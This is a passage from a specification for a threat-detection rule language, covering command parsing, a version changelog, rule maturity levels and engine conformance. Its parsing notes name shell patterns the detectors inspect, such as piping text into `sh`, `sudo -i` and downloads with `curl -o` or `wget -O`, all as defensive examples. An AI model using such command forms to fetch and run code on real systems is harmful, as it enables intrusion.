  (`sudo -i`, `env -C`), the script a pipe sends a shell from a stage that prints its own
  words (`echo 'cmd' | sh`), a PowerShell's `-Command` script, and the commands an
  interpreter's inline script runs through a
  call with literal arguments (`os.system("..")`), three levels deep. A declaration
  (`export`) is an entry. `file_effects` and `file_writes` list the file a download saves
  (`curl -o`, `wget -O`), `dd of=`, and the local destination of `scp` and `rsync`;
  `file_writes` also lists the directory an archive or a clone lands in.
  [Predicates](#predicates): named expressions a rule calls, defined by the pack's
  definitions files. A major version because the changes to `name` and to which commands are
  listed change what v1.2 defined those to hold ([Versioning](#versioning)).
- **v1.2**: the derived field `e.command.parsed_commands`.
- **v1.1**: `correlation.order` (`sequence` default, or `any` for order-insensitive steps),
  and the per-rule `spec` field with the engine rules above.
- **v1**: initial version.

## Maturity ladder

`status` gates what a rule must prove:

- `experimental` — valid (all CEL compiles) and ≥ 1 fixture.
- `stable` — valid, **and** at least one `match` fixture **and** at least one `no_match`
  fixture, **and** all fixtures produce their declared verdict.
- `deprecated` — must still parse and validate; fixtures optional.

A pack MUST NOT contain duplicate `id`s.

## Conformance

An engine conforms if, for every rule in a pack:

1. It loads the pack's definitions, then loads and validates the rule against them
   (structural + CEL compile/type-check).
2. It enforces the maturity gate for the rule's `status`.
3. For every fixture, evaluating `events` yields the declared `verdict`.

and, for the pack's definitions, every fixture of every predicate definition yields its
declared `verdict`, and every catalog's examples and counterexamples hold. An engine is not
required to run the definitions' fixtures each time it loads a pack, as it is not required to
run a rule's.

The reference implementation lives in
`pkg/asymptoteobserve/threatrules` and is exercised by its conformance test.
